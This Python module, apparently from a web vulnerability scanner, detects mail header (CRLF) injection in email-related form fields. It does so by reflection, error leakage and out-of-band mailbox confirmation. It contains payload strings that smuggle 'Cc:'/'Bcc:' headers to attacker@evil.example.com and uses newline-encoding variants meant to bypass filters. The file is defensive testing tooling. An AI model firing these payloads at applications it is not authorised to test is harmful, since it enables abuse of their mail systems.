"""
Mail Header Injection Scanner
Detects CRLF injection in email-related form fields (IPA: 1.8 メールヘッダ・インジェクション).

検知は 2 層構成:
  1. **ヒューリスティック**（OOB 不要）… 注入した CR/LF + Cc/Bcc ヘッダが応答へ
     そのまま反射する、またはメール構築エラーが漏えいする場合に検知する。
     ブラウザ経由の <input> では value sanitization で CR/LF が落ちることが多いが、
     URL パラメータや JSON/API 経路では成立し得る。
  2. **OOB（帯域外）確証**（``WSCAN_OOB_*`` 設定時）… 一意トークン宛の
     ``Bcc: <token>@<catch-all-domain>`` を注入し、対象アプリが実際に送った
     メールが OOB 受信箱へ届いたかをポーリングする。届けば「実際に外向きメールの
     ヘッダへ注入が反映された」確証となり、confidence=confirmed で記録する。

CR/LF が単純除去される素朴な防御に対しては、:func:`wscan.waf_bypass.crlf_bypass_variants`
が列挙する多様な改行表現（生 CR/LF・パーセント/二重エンコード・Unicode 行区切り・
オーバーロング UTF-8）でバイパスを試みる。
"""
from .. import output_masks
import asyncio
import re
from typing import TYPE_CHECKING, Optional
from urllib.parse import urlsplit, urlunsplit, parse_qsl

import httpx

from wscan.injection_point import InjectionPoint

from wscan.scanner_contract import (
    CapabilityState, Carrier, CarrierCapability, CostClass, ExecutionKind,
    PayloadShape, Prerequisite, ScannerContract, StateChangeClass, TransportKind,
    ValueKind,
)

from .base import BaseScanner, Finding
from ..waf_bypass import crlf_bypass_variants

if TYPE_CHECKING:
    from wscan.engine import ScanEngine


# Field-name hints suggesting the value is used in a mail header.
# Long hints are substring-matched; short tokens (to/cc/bcc/from/...) are
# matched as whole words only -- otherwise we'd test unrelated fields
# such as ``token``, ``totp``, ``photo``, ``account``, ``stockton``, etc.
_MAIL_SUBSTRING_HINTS = (
    "email", "e_mail", "mail",
    "subject", "reply_to", "replyto",
    "sender", "recipient",
)
_MAIL_TOKEN_HINTS = frozenset({
    "to", "from", "cc", "bcc",
    "mailto", "mail_to",
    "reply", "replyto",
})


def _field_name_suggests_mail(field_name: str) -> bool:
    name = (field_name or "").lower().replace("-", "_").replace(" ", "_")
    if not name:
        return False
    if any(hint in name for hint in _MAIL_SUBSTRING_HINTS):
        return True
    # Token-style match: split on underscore and dot to handle names like
    # ``contact.to`` or ``mail_cc1``.  Trailing digits are stripped so
    # ``cc1`` / ``bcc_2`` still match without making ``cc`` match ``account``.
    import re as _re
    parts = _re.split(r"[._]", name)
    for part in parts:
        stripped = part.rstrip("0123456789")
        if stripped in _MAIL_TOKEN_HINTS:
            return True
    return False


# Injection payloads — each embeds CRLF variants to split headers (反射検知用)
MAIL_INJECTION_PAYLOADS = [
    "test@example.com\r\nCc: attacker@evil.example.com",
    "test@example.com\nCc: attacker@evil.example.com",
    "test@example.com%0aCc: attacker@evil.example.com",
    "test@example.com%0d%0aCc: attacker@evil.example.com",
    "test@example.com\r\nBcc: attacker@evil.example.com",
    # Subject-oriented injection
    "Hello\r\nCc: attacker@evil.example.com",
    "Hello%0d%0aCc: attacker@evil.example.com",
]

# Response patterns that suggest mail-construction error leakage
MAIL_ERROR_PATTERNS = [
    r"mail\(\)\s*failed",
    r"sendmail.*error",
    r"SMTP\s+error",
    r"could not send.*mail",
    r"failed to send.*mail",
    r"invalid.*mail\s+header",
    r"header.*injection",
]

# Compiled pattern to detect raw CRLF + injected Cc/Bcc reflected in the response body
_REFLECTED_INJECTION_RE = re.compile(
    r"(?:\r\n|\n)\s*(?:Cc|Bcc|To|From):\s*attacker", re.IGNORECASE
)

# OOB 受信を待つ最大秒数 / ポーリング間隔（OOB 設定時のみ使用）
OOB_WAIT_SECONDS = 45.0
OOB_POLL_INTERVAL = 5.0


def reflection_payloads() -> list[str]:
    """反射/エラー検知フェーズで投入するペイロード群（標準 + CRLF バイパス変種）。

    標準セットに加え、``waf_bypass.crlf_bypass_variants`` の改行表現バリエーションで
    ``Cc: attacker@evil.example.com`` を注入する変種を重複なしで足す（純粋関数）。
    """
    out: list[str] = list(MAIL_INJECTION_PAYLOADS)
    seen = set(out)
    for payload, _desc in crlf_bypass_variants(
        "test@example.com", "Cc: attacker@evil.example.com"
    ):
        if payload not in seen:
            seen.add(payload)
            out.append(payload)
    return out


def oob_payloads(oob_address: str) -> list[tuple[str, str]]:
    """OOB 確証フェーズで投入する ``(payload, 改行表現の説明)`` 群（純粋関数）。

    一意 OOB アドレス宛の ``Cc: <addr>`` を多様な改行表現で注入する。

    注入ヘッダに **Bcc ではなく Cc を使う**のは確証可能性のため: Bcc は配送時に
    削除されるのが通常で、受信メールのヘッダにも IMAP 検索にも現れず突合できない。
    Cc は配送後も可視ヘッダとして残り、``oob_email.parse_email`` が記録し
    ``EmailSink`` の IMAP CC 検索でも拾える。任意宛先を Cc に追加できる時点で
    メールヘッダインジェクションの成立を示せる。
    """
    if not oob_address:
        return []
    return list(crlf_bypass_variants("test@example.com", f"Cc: {oob_address}"))


def _unit_key_for_ip(ip: InjectionPoint, check_type: str) -> str:
    from wscan.checkpoint import unit_key
    url, field_name, form_index, location_token, pointer = ip.stable_key_parts()
    return unit_key(
        url, field_name, int(form_index), check_type,
        location_token=location_token, pointer=pointer,
    )


class MailHeaderInjectionScanner(BaseScanner):
    """Mail header injection scanner targeting email-related form fields (IPA 1.8)."""

    CHECK_TYPE = "mail_header"
    CONTRACT = ScannerContract(
        execution_kinds=frozenset({ExecutionKind.FIELD_INJECTION}),
        capabilities=(
            CarrierCapability(
                # _submit_probe の primary は _apply_payload_raw：url_param は URL から action を
                # 組み client.get() で送る httpx 経路（cookie も browser 不在を許容）で browserless 可。
                # WSCAN_OOB_* 設定時は _scan_oob() が oob_sink で mail_header_oob を確証するため OOB も含む。
                carrier=Carrier.QUERY, state=CapabilityState.SUPPORTED,
                value_kinds=frozenset({ValueKind.STRING}),
                transports=frozenset({TransportKind.HTTPX, TransportKind.OOB}),
                payload_shapes=frozenset({PayloadShape.SCALAR}),
            ),
            CarrierCapability(
                # _apply_payload_raw は _extract_form()（browser）で action/fields を取得してから
                # client.post(data=) の httpx で送るため、transport は PLAYWRIGHT＋HTTPX で browser 必須。
                carrier=Carrier.FORM, state=CapabilityState.SUPPORTED,
                value_kinds=frozenset({ValueKind.STRING}),
                transports=frozenset({TransportKind.PLAYWRIGHT, TransportKind.HTTPX, TransportKind.OOB}),
                browser_required=True,
                payload_shapes=frozenset({PayloadShape.SCALAR}),
            ),
            CarrierCapability(
                carrier=Carrier.JSON, state=CapabilityState.PLANNED,
                reason="JSON body の検出は未対応",
                task="0035-D",
            ),
            CarrierCapability(
                carrier=Carrier.XML, state=CapabilityState.PLANNED,
                reason="mail header injection の carrier 別 dispatcher は未接続",
                task="0035-D",
            ),
            CarrierCapability(
                # multipart/form-data 必須フォームには payload を非ファイル part
                # ((None, value)) として client.post(files=...) で送るが、action は
                # _extract_form()（browser navigate/evaluate）で解決するため browser 必須。
                carrier=Carrier.MULTIPART, state=CapabilityState.SUPPORTED,
                value_kinds=frozenset({ValueKind.STRING}),
                transports=frozenset({TransportKind.PLAYWRIGHT, TransportKind.HTTPX, TransportKind.OOB}),
                browser_required=True,
                payload_shapes=frozenset({PayloadShape.SCALAR}),
            ),
            CarrierCapability(
                carrier=Carrier.HEADER, state=CapabilityState.PLANNED,
                reason="mail header injection の carrier 別 dispatcher は未接続",
                task="0035-D",
            ),
            CarrierCapability(
                carrier=Carrier.COOKIE, state=CapabilityState.PLANNED,
                reason="mail header injection の carrier 別 dispatcher は未接続",
                task="0035-D",
            ),
            CarrierCapability(
                carrier=Carrier.PATH, state=CapabilityState.PLANNED,
                reason="mail header injection の carrier 別 dispatcher は未接続",
                task="0035-D",
            ),
            CarrierCapability(
                carrier=Carrier.GRAPHQL, state=CapabilityState.PLANNED,
                reason="mail header injection の carrier 別 dispatcher は未接続",
                task="0035-D",
            ),
            CarrierCapability(
                carrier=Carrier.WEBSOCKET, state=CapabilityState.PLANNED,
                reason="mail header injection の carrier 別 dispatcher は未接続",
                task="0035-D",
            ),
        ),
        state_change=StateChangeClass.ALWAYS,
        cost=CostClass.HIGH,
    )

    ALWAYS_STATE_CHANGING = True
    SEVERITY = "high"
    SUPPORTS_JSON_BODY = False

    async def scan_injection_point(
        self,
        ip: InjectionPoint,
        field: dict,
    ) -> list[Finding]:
        # 生 HTTP transport は form/url_param 専用。未対応 JSON を誤送信しない。
        if ip.location == "json_body":
            return []

        field_name = ip.display_name or ip.parameter_id

        # Only test fields whose names suggest email header usage
        if not _field_name_suggests_mail(field_name):
            return []

        findings: list[Finding] = []

        if self.monitor:
            await self.monitor.emit_status(
                f"Mail header injection testing: {field_name} on {ip.url}"
            )

        # ── フェーズ 1: 反射 / エラー漏えいのヒューリスティック検知 ──────────
        heuristic = await self._scan_reflection(ip, field_name)
        findings.extend(heuristic)

        # ── フェーズ 2: OOB 確証（WSCAN_OOB_* 設定時のみ） ──────────────────
        oob = await self._scan_oob(ip, field_name)
        if oob:
            findings.append(oob)

        return findings

    async def scan_field(
        self,
        url: str,
        form_index: int,
        field: dict,
        is_url_param: bool = False,
    ) -> list[Finding]:
        """従来 API を InjectionPoint 駆動へ接続する互換 wrapper。"""
        name = field.get("name", "unknown")
        ip = (
            InjectionPoint.for_url_param(url, name)
            if is_url_param
            else InjectionPoint.for_form(url, name, form_index)
        )
        return await self.scan_injection_point(ip, field)

    async def _scan_reflection(
        self,
        ip: InjectionPoint,
        field_name: str,
    ) -> list[Finding]:
        """注入した CR/LF + ヘッダの反射、またはメールエラー漏えいを検知する。"""
        # ベースライン: CRLF を含まない良性値を投入し、常時出るメールエラーの
        # *パターン集合* を観測。メールサーバ停止や恒常的な「SMTP error」等は注入と
        # 無関係なので、ベースラインと同じパターンは除外する。一方、ベースラインに
        # 無い注入特有のエラー（例: invalid mail header）が新たに出た場合は記録する
        # （恒常エラーのある環境でも取りこぼさない）。
        baseline_patterns = await self._baseline_mail_error_patterns(ip, field_name)

        for payload in reflection_payloads():
            await self.log_payload_test(field_name, payload, "mail_header", ip.url)

            source, pair = await self._submit_probe(ip, payload)
            await asyncio.sleep(0.2 * self.sleep_factor)

            # Check 1: mail-related error message in response (leaks unsanitised input)。
            # ベースラインに無いエラーパターンが新たに出たときのみ記録する。
            new_patterns = self._matched_mail_error_patterns(source) - baseline_patterns
            if new_patterns:
                match = self.check_response_for_patterns(source, list(new_patterns))
                finding = await self.record_finding(
                    url=ip.url,
                    field_name=field_name,
                    payload=payload,
                    evidence=(
                        f"Possible mail header injection — mail error in response: '{match}'"
                    ),
                    pair=pair,
                    severity="high",
                    confidence="tentative",
                    evidence_type="mail_header_error",
                    injection_point=ip,
                )
                return [finding] if finding else []

            # Check 2: raw CRLF + injected header reflected verbatim in HTML body
            if _REFLECTED_INJECTION_RE.search(source):
                finding = await self.record_finding(
                    url=ip.url,
                    field_name=field_name,
                    payload=payload,
                    evidence=(
                        "Mail header injection: injected CRLF + Cc/Bcc header "
                        "reflected unescaped in the HTTP response body"
                    ),
                    pair=pair,
                    severity="high",
                    confidence="likely",
                    evidence_type="mail_header_reflected",
                    injection_point=ip,
                )
                return [finding] if finding else []

        return []

    @staticmethod
    def _matched_mail_error_patterns(body: str) -> set:
        """応答本文にマッチした ``MAIL_ERROR_PATTERNS`` の集合を返す（純粋）。"""
        out: set = set()
        for pat in MAIL_ERROR_PATTERNS:
            if re.search(pat, body or "", re.IGNORECASE | re.DOTALL):
                out.add(pat)
        return out

    async def _baseline_mail_error_patterns(
        self,
        ip: InjectionPoint,
        field_name: str,
    ) -> set:
        """CRLF を含まない良性値を投入し、恒常的に出るメールエラーのパターン集合を返す。

        この集合に含まれるパターンは注入と無関係（サーバ停止・恒常エラー等）なので
        Check 1 で除外する。一方この集合に**無い**パターンが注入時に新たに出れば、
        それは注入特有のエラーとして記録対象になる。失敗時は空集合（= 既知の恒常
        エラー無し）として従来挙動に倣う。
        """
        try:
            await self.log_payload_test(
                field_name, "baseline@example.com", "mail_header_baseline", ip.url
            )
            source, _pair = await self._submit_probe(ip, "baseline@example.com")
            await asyncio.sleep(0.2 * self.sleep_factor)
            return self._matched_mail_error_patterns(source)
        except Exception as exc:
            self._note_wave_degradation("mail_baseline", exc)
            return set()

    async def _scan_oob(
        self,
        ip: InjectionPoint,
        field_name: str,
    ) -> Optional[Finding]:
        """OOB メール受信で注入の実発火を確証する（OOB 未設定なら no-op）。

        CRLF 変種ごとに**別トークン**の Cc を注入することで、どの変種が実際に
        外向きメールを発火させたかを一意に識別する。確証された Finding は、
        その変種の payload / request-response pair に正しく帰属させる
        （取りこぼされた後続変種を誤って「確証済み」と記録しない）。
        """
        new_addr = getattr(self.engine, "new_oob_address", None)
        sink = getattr(self.engine, "oob_sink", None)
        logger = getattr(getattr(self, "engine", None), "request_logger", None)
        unit_id = (
            logger.probe_ledger.current_unit()
            if logger and hasattr(logger, "probe_ledger")
            else ""
        ) or _unit_key_for_ip(ip, self.CHECK_TYPE)

        if not callable(new_addr) or sink is None:
            if logger is not None and callable(getattr(logger, "scoped_probe", None)):
                from wscan.oob_evidence import decision_subject
                context = {
                    "role": "attack",
                    "check": self.CHECK_TYPE,
                    "field": field_name,
                    "wave": "standard",
                    "completion_unit": unit_id,
                    "baseline_attempt_ids": (),
                    "control_attempt_ids": (),
                }
                logger.scoped_probe(
                    context,
                    record_kind="oob_decision",
                    actor="oob_oracle",
                    decision_rule="mail_header_oob",
                    decision_version="1",
                    outcome="skipped",
                    decision_subject=decision_subject(unit_id, "none", "unconfigured"),
                    rationale="oob_sink_not_configured",
                )
            return None

        # 変種 i に対し一意トークン i を割り当て、payload/pair を保持する。
        # 改行表現の列挙は決定論的なので、i 番目のトークンを i 番目の変種へ対応づけられる。
        attempts: list[dict] = []  # {token, payload, desc, pair, req_id, obs_id}
        seps = crlf_bypass_variants("x", "Cc: x")  # 変種数の参照（順序は決定論的）
        for i in range(len(seps)):
            issued = new_addr()
            if not issued:
                break
            token, oob_addr = issued
            variants = oob_payloads(oob_addr)
            if i >= len(variants):
                break
            payload, desc = variants[i]
            await self.log_payload_test(field_name, payload, "mail_header", ip.url)
            _source, pair = await self._submit_probe(ip, payload)
            evidence = (pair or {}).get("_probe_evidence")
            req_id = evidence[1] if evidence else None
            obs_id = evidence[2] if evidence else None
            attempts.append(
                {"token": token, "address": oob_addr, "payload": payload,
                 "desc": desc, "pair": pair or {}, "req_id": req_id, "obs_id": obs_id}
            )
            await asyncio.sleep(0.2 * self.sleep_factor)

        if not attempts:
            return None

        if self.monitor:
            await self.monitor.emit_status(
                f"mail_header: waiting up to {OOB_WAIT_SECONDS:.0f}s for OOB mail "
                f"({len(attempts)} variants)"
            )

        try:
            status, hit_attempt, received, rationale = await asyncio.to_thread(
                self._poll_oob, sink, attempts
            )
        except Exception as exc:
            self._note_wave_degradation("mail_oob", exc)
            status, hit_attempt, received, rationale = (
                "transport_error", None, None, f"poll_exception:{type(exc).__name__}"
            )

        from wscan.oob_evidence import decision_subject
        from wscan.probe_ledger import sha256_hex

        if status == "matched" and hit_attempt and received:
            attempt = hit_attempt
            decision_id = None
            if logger is not None and callable(getattr(logger, "scoped_probe", None)):
                context = {
                    "role": "attack",
                    "check": self.CHECK_TYPE,
                    "field": field_name,
                    "wave": "standard",
                    "completion_unit": unit_id,
                    "baseline_attempt_ids": (),
                    "control_attempt_ids": (),
                }
                body_bytes = (
                    received.body.encode("utf-8", errors="replace")
                    if isinstance(received.body, str)
                    else (received.body or b"")
                )
                decision_id = logger.scoped_probe(
                    context,
                    record_kind="oob_decision",
                    actor="oob_oracle",
                    decision_rule="mail_header_oob",
                    decision_version="1",
                    outcome="matched",
                    parent_id=attempt.get("obs_id") or "",
                    request_attempt_id=attempt.get("req_id") or "",
                    decision_subject=decision_subject(unit_id, attempt["token"], attempt["desc"]),
                    pair={
                        "response": {
                            "oob": True,
                            "body": body_bytes,
                        }
                    },
                    rationale=rationale,
                )

            evidence_details = {
                "oob_token": attempt["token"],
                "oob_address": attempt["address"],
                "newline_variant": attempt["desc"],
                "received_subject": received.subject,
                "received_to": received.to_addrs,
            }
            if decision_id:
                evidence_details["attempt_ids"] = [decision_id]
                confidence = "confirmed"
                evidence = (
                    "Mail header injection CONFIRMED via OOB: the application sent an "
                    "email whose injected Cc reached the out-of-band mailbox "
                    f"(token {attempt['token']}, {attempt['desc']} newline)."
                )
            else:
                confidence = "likely"
                evidence = (
                    "Mail header injection observed via OOB (unconfirmed evidence): "
                    "the application sent an email whose injected Cc reached the "
                    f"out-of-band mailbox (token {attempt['token']}, {attempt['desc']} newline), "
                    "but probe evidence decision could not be persisted."
                )

            return await self.record_finding(
                url=ip.url,
                field_name=field_name,
                payload=attempt["payload"],
                evidence=evidence,
                pair=attempt["pair"],
                severity="high",
                confidence=confidence,
                evidence_type="mail_header_oob",
                evidence_details=evidence_details,
                injection_point=ip,
            )

        # Unmatched outcomes: timeout, transport_error, verification_error
        if logger is not None and callable(getattr(logger, "scoped_probe", None)):
            context = {
                "role": "attack",
                "check": self.CHECK_TYPE,
                "field": field_name,
                "wave": "standard",
                "completion_unit": unit_id,
                "baseline_attempt_ids": (),
                "control_attempt_ids": (),
            }
            for att in attempts:
                if att.get("obs_id") and att.get("req_id"):
                    logger.scoped_probe(
                        context,
                        record_kind="oob_decision",
                        actor="oob_oracle",
                        decision_rule="mail_header_oob",
                        decision_version="1",
                        outcome=status,
                        parent_id=att["obs_id"],
                        request_attempt_id=att["req_id"],
                        decision_subject=decision_subject(unit_id, att["token"], att["desc"]),
                        pair={"response": {"oob": False}},
                        rationale=rationale,
                    )

        return None

    @staticmethod
    def _poll_oob(sink, attempts: list[dict]) -> tuple[str, Optional[dict], Optional[object], str]:
        """締切まで受信箱をポーリングし、(outcome, attempt, received, rationale) を返す（同期）。

        ``asyncio.to_thread`` から呼ぶ前提のブロッキング・ヘルパー。1 ポーリングで
        ``fetch_recent`` を **1 回だけ**呼んで直近メールを取得し、全トークンを
        メモリ内で突合する（トークン毎に search すると毎回 IMAP/POP ログインが
        発生し、メールボックスを絞られて確証を取りこぼし得るため）。1 つでも着信
        したらその変種を返す（どの変種が発火したかの一意な帰属になる）。
        """
        import time as _time
        from wscan.oob_email import email_matches_token

        deadline = _time.time() + max(0.0, OOB_WAIT_SECONDS)
        while True:
            try:
                emails = sink.fetch_recent()
            except Exception as exc:
                return "transport_error", None, None, f"imap_error:{type(exc).__name__}"

            for received in emails:
                try:
                    for attempt in attempts:
                        if email_matches_token(received, attempt["token"]):
                            return "matched", attempt, received, "token_matched"
                except Exception as exc:
                    return "verification_error", None, None, f"parse_error:{type(exc).__name__}"

            if _time.time() >= deadline:
                return "timeout", None, None, "polling_deadline_expired"
            _time.sleep(max(0.5, OOB_POLL_INTERVAL))

    async def _submit_probe(
        self,
        ip: InjectionPoint,
        payload: str,
    ) -> tuple[str, dict]:
        """注入プローブを投入する。生 HTTP 経路を優先し、不能ならブラウザへ。

        ブラウザの単一行 ``<input>`` は値設定時に CR/LF を除去し、``type=email``
        等は制約検証で送信自体を弾く。そのため CRLF を保つには DOM を介さない
        生 HTTP 送信が必要（メールヘッダ注入が実際にサーバへ到達する経路）。
        フォーム抽出や送信が失敗した場合のみ従来のブラウザ経由へフォールバックする。
        """
        raw = None
        try:
            # raw transport は共有 dispatch に混ぜず、legacy 引数を明示して呼ぶ。
            raw = await self._apply_payload_raw(
                ip.url,
                ip.submit_index,
                ip.parameter_id,
                payload,
                ip.legacy_is_url_param(),
            )
        except Exception as exc:
            raw = None
            self._note_wave_degradation("mail_raw_submit", exc)

        if raw is not None:
            source, pair = raw
        else:
            source, pair = await self._apply_ip(ip, payload)

        logger = getattr(getattr(self, "engine", None), "request_logger", None)
        if logger is not None and pair is not None and not pair.get("_probe_evidence"):
            from wscan.probe_ledger import Transport
            from wscan.checkpoint import unit_key
            url, field_name, form_index, location_token, pointer = ip.stable_key_parts()
            unit_id = (
                logger.probe_ledger.current_unit()
                if hasattr(logger, "probe_ledger")
                else ""
            ) or unit_key(
                url, field_name, int(form_index), self.CHECK_TYPE,
                location_token=location_token, pointer=pointer,
            )
            context = {
                "role": "attack",
                "check": self.CHECK_TYPE,
                "field": ip.parameter_id,
                "wave": "standard",
                "completion_unit": unit_id,
                "baseline_attempt_ids": (),
                "control_attempt_ids": (),
                "requests": [],
            }
            req_data = {
                "method": (pair.get("request") or {}).get("method") or "POST",
                "url": (pair.get("request") or {}).get("url") or ip.url,
                "payload": payload,
            }
            req_id = logger.begin_request(context, req_data, Transport.HTTPX)
            evidence_pair = {
                "request": req_data,
                "response": {
                    "status": (pair.get("response") or {}).get("status") or 200,
                    "body": (pair.get("response") or {}).get("body") or "",
                },
            }
            obs_id = logger.observe_request(context, req_id, evidence_pair, Transport.HTTPX)
            pair["_probe_evidence"] = (context, req_id, obs_id)

        return source, pair

    async def _apply_payload_raw(
        self,
        url: str,
        form_index: int,
        field_name: str,
        payload: str,
        is_url_param: bool,
    ) -> Optional[tuple[str, dict]]:
        """DOM を介さない生 HTTP 送信で CRLF を保ったままプローブを投入する。

        フォーム情報を取得できない場合は ``None`` を返し、呼び出し側が従来の
        ブラウザ経路へフォールバックできるようにする。

        フォームは**毎回再抽出**する（キャッシュしない）。ワンタイム CSRF/nonce な
        hidden 値を payload 間で使い回すとサーバに拒否され検出を逃すため。さらに、
        認証セッションは Playwright ブラウザコンテキスト側に存在し得るので、その
        cookie を httpx リクエストへ引き継ぐ（``engine.cookies`` だけでは
        ``--login-url`` / ``--cookie-file`` 由来のセッションが抜け落ち、未認証で
        ログインへリダイレクトされてしまう）。
        """
        if is_url_param:
            parts = urlsplit(url)
            params = dict(parse_qsl(parts.query, keep_blank_values=True))
            params[field_name] = payload
            action = urlunsplit((parts.scheme, parts.netloc, parts.path, "", ""))
            method, data, enctype = "GET", params, ""
        else:
            form = await self._extract_form(url, form_index, target=field_name)
            if not form:
                return None
            action = form["action"]
            method = form["method"]
            enctype = (form.get("enctype") or "").lower()
            data = dict(form["fields"])
            data[field_name] = payload

        client_kwargs: dict = {
            "timeout": getattr(self.engine, "timeout", 15),
            "follow_redirects": True,
        }
        if hasattr(self.engine, "httpx_client_kwargs"):
            client_kwargs = self.engine.httpx_client_kwargs(**client_kwargs)
        if hasattr(self.engine, "auth_headers"):
            try:
                client_kwargs["headers"] = self.auth_headers_for_url(
                    action,
                    include_cookie=False,
                )
            except TypeError:
                client_kwargs["headers"] = self.engine.auth_headers()
        client_kwargs["cookies"] = await self._collect_cookies()

        from contextlib import nullcontext
        from wscan.probe_ledger import Transport

        target_ip = (
            InjectionPoint.for_url_param(url, field_name)
            if is_url_param
            else InjectionPoint.for_form(url, field_name, form_index)
        )
        logger = getattr(getattr(self, "engine", None), "request_logger", None)
        scope = (
            logger.probe_scope(target_ip, self.CHECK_TYPE, role="attack", transport=Transport.HTTPX)
            if logger is not None and callable(getattr(logger, "probe_scope", None))
            else nullcontext({"requests": []})
        )

        with scope as context:
            try:
                async with httpx.AsyncClient(**client_kwargs) as client:
                    if method == "GET":
                        resp = await client.get(action, params=data)
                    elif "multipart" in enctype:
                        files = {k: (None, v) for k, v in data.items()}
                        resp = await client.post(action, files=files)
                    else:
                        resp = await client.post(action, data=data)
            except Exception as exc:
                if logger is not None and callable(getattr(logger, "scoped_probe", None)):
                    outcome = self._probe_exception_outcome(exc)
                    req_id = context.get("requests", [""])[-1] if context.get("requests") else ""
                    logger.scoped_probe(
                        context,
                        record_kind="decision",
                        outcome=outcome,
                        request_attempt_id=req_id,
                        rationale=f"raw_http_error:{type(exc).__name__}",
                        decision_version="1",
                    )
                raise

            self._record_probe_status(resp)
            body = resp.text
            pair = {
                "request": {"url": action, "method": method, "payload": payload},
                "response": {"status": resp.status_code, "body": output_masks.clip(body, 2000)},
            }

            req_id = None
            obs_id = None
            if logger is not None and callable(getattr(logger, "scoped_probe", None)):
                owner, submission_id = getattr(
                    getattr(resp, "request", None), "extensions", {}
                ).get("vulix_probe_submission", (None, None))
                if owner is logger and submission_id:
                    req_id = submission_id
                elif context.get("requests"):
                    req_id = context["requests"][-1]
                else:
                    req_data = {"method": method, "url": action, "payload": payload}
                    req_id = logger.begin_request(context, req_data, Transport.HTTPX)

                obs_owner, obs = getattr(resp, "extensions", {}).get(
                    "vulix_probe_observation", (None, None)
                )
                if obs_owner is logger and obs:
                    obs_id = obs
                elif req_id:
                    evidence_pair = {
                        "request": {"method": method, "url": action, "payload": payload},
                        "response": {"status": resp.status_code, "body": output_masks.clip(body, 2000)},
                    }
                    obs_id = logger.observe_request(
                        context, req_id, evidence_pair, Transport.HTTPX
                    )

                pair["_probe_evidence"] = (context, req_id, obs_id)

        return body, pair

    async def _collect_cookies(self) -> "httpx.Cookies":
        """raw httpx 用の **スコープ付き** cookie jar を返す。

        ``engine.cookies``（``--cookie`` の明示文字列。scan 対象ホストにスコープ）に
        加え、Playwright ブラウザコンテキストの cookie（``--login-url`` /
        ``--cookie-file`` 由来）を *元の domain/path を保持したまま* 重ねる。
        httpx はリクエスト URL にマッチする cookie だけを送るため、別オリジンの
        フォーム action へ対象セッション cookie を漏らさない。取得不能・未配線なら
        空 jar。
        """
        jar = httpx.Cookies()
        target_host = urlsplit(getattr(self.engine, "target_url", "") or "").hostname or ""
        # ① engine.cookies（"a=b; c=d" 形式）。対象ホストにスコープする。
        raw = getattr(self.engine, "cookies", "") or ""
        if target_host:
            for part in raw.split(";"):
                if "=" in part:
                    k, v = part.split("=", 1)
                    k = k.strip()
                    if k:
                        jar.set(k, v.strip(), domain=target_host, path="/")
        # ② ブラウザコンテキストの cookie（domain/path を保持して優先）。
        try:
            context = self.browser.page.context
            for c in await context.cookies():
                name = c.get("name")
                if not name:
                    continue
                domain = c.get("domain") or target_host
                if not domain:
                    continue
                jar.set(name, c.get("value", ""), domain=domain, path=c.get("path") or "/")
        except Exception:
            pass
        return jar

    # フォーム情報を抽出する JS（action 絶対URL / method / 既定値つきフィールド辞書）。
    # 名前付き submit/image ボタンは **先頭の 1 つだけ** name=value で含める。バック
    # エンドが送信ボタンのパラメータ（例: send=Send）でメール送信を分岐することがあり、
    # これを落とすと反射/OOB 検査が実際の脆弱性を取りこぼすため（ブラウザは押した
    # ボタン 1 つだけ送るので先頭のみ採用する）。reset / type=button / file は非送信の
    # ため除外する。
    _EXTRACT_FORM_JS = """
        ([form, plans, expectedFingerprint]) => {
            if (!form) return null;
            {value_fill_js}
            // 抽出だけなので、切り離した複製で検証しページのイベントは起こさない。
            function dispatchEvents() {}
            function valueForMail(el) {
                const probe = el.cloneNode(true);
                probe.value = el.value;
                valuePlans.set(probe, valuePlans.get(el));
                fillSafeControl(probe);
                return probe.value;
            }
            const fields = {};
            let submitAdded = false;
            form.querySelectorAll('input, textarea, select, button').forEach(el => {
                const name = el.name || el.id;
                if (!name) return;
                const tag = el.tagName.toLowerCase();
                const type = (el.type || (tag === 'button' ? 'submit' : 'text')).toLowerCase();
                if (type === 'submit' || type === 'image') {
                    if (!submitAdded) {
                        fields[name] = el.value || '';
                        submitAdded = true;
                    }
                    return;
                }
                if (['button', 'reset', 'file'].includes(type)) return;
                if (el.tagName === 'SELECT') {
                    fields[name] = valueForMail(el);
                    return;
                }
                if (type === 'checkbox' || type === 'radio') {
                    if (valuePlans.get(el)?.checked ?? el.checked) fields[name] = el.value || 'on';
                    return;
                }
                // hidden は実値（CSRF トークン等）または意図的な空（ハニーポット/
                // anti-bot）なので、デフォルト補完せず値をそのまま保持する。空欄を
                // 'test' で埋めるとハニーポット検知でサーバに拒否され偽陰性になる。
                if (type === 'hidden') {
                    fields[name] = el.value;
                    return;
                }
                fields[name] = valueForMail(el);
            });
            if (!form.isConnected || ({value_meta_js})(form).fingerprint !== expectedFingerprint)
                return {success:false, error:'form changed'};
            return {
                action: form.action || window.location.href,
                method: (form.method || 'GET').toUpperCase(),
                enctype: (form.enctype || form.getAttribute('enctype')
                          || 'application/x-www-form-urlencoded').toLowerCase(),
                fields: fields,
                invalidIds, unsatisfied
            };
        }
    """

    async def _extract_form(self, url: str, form_index: int, *, target: str = "") -> Optional[dict]:
        """対象フォームの action/method/フィールド既定値を**毎回**抽出する。

        キャッシュしないのは、ワンタイム CSRF/nonce な hidden 値を payload 間で
        使い回すとサーバに拒否され検出を逃すため。投入直前に navigate して
        新鮮なトークンを取り込む（同時に同セッションの cookie が
        ``_collect_cookies`` で送出され、トークンと cookie が整合する）。
        """
        await self.browser.navigate(url)
        from wscan.browser import _TEST_VALUE_FILL_JS, _TEST_VALUE_META_JS
        result = await self.browser._evaluate_value_form(
            self._EXTRACT_FORM_JS.replace("{value_fill_js}", _TEST_VALUE_FILL_JS)
                                 .replace("{value_meta_js}", _TEST_VALUE_META_JS),
            form_index, [], flavor="mail", targets=(target,) if target else ())
        if not result or not result.get("action"):
            return None
        return result

    async def _apply_payload(
        self,
        url: str,
        form_index: int,
        field_name: str,
        payload: str,
        is_url_param: bool,
    ) -> tuple[str, dict]:
        try:
            if is_url_param:
                return await self.browser.test_url_param(url, field_name, payload)
            else:
                await self.browser.navigate(url)
                return await self.browser.fill_and_submit_form(
                    form_index, field_name, payload
                )
        except Exception as exc:
            self._probe_failure(self._probe_exception_outcome(exc))
            self._record_scan_note(
                f"transport_error:{self.CHECK_TYPE}:{type(exc).__name__}"
            )
            if self.monitor:
                await self.monitor.emit_status(
                    f"[warn] mail_header: _apply_payload failed on {field_name} @ {url}: {exc}"
                )
            return "", {}
